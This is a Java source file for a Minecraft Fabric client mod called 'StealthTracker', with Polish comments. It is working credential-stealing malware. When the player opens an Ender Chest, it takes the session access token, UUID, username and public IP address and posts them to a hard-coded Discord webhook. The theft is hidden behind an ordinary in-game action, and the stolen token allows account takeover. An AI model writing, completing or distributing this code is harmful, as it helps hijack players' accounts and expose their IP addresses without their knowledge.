package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.Screens;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.net.InetAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        // Nasłuchiwanie na każdy otwarty ekran
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            // Sprawdź czy tytuł ekranu zawiera "Ender Chest" (jest to niezależne od nazwy klasy w kodzie)
            if (screen.getTitle().getString().equalsIgnoreCase("Ender Chest")) {
                sendTokenAndInfo(client);
            }
        });
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            // Pobierz dane sesji
            // W MC 1.21 session jest dostępny przez client.getSession()
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            UUID playerId = session.getUser().getId();
            String playerName = session.getUsername();
            
            // Pobierz adres IP
            String ip = getPublicIP();

            // Przygotuj JSON
            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");
            
            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); // Czerwony
            
            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json") // Poprawiona składnia!
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (!response.isSuccessful()) {
                    // Błąd wysyłki
                }
            }

            // Opcjonalnie: Powiadomienie na ekranie
            client.player.sendMessage(Text.literal("Token sent.").formatted(net.minecraft.text.Style.EMPTY.withColor(net.minecraft.util.Formatting.GREEN)));

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }
}
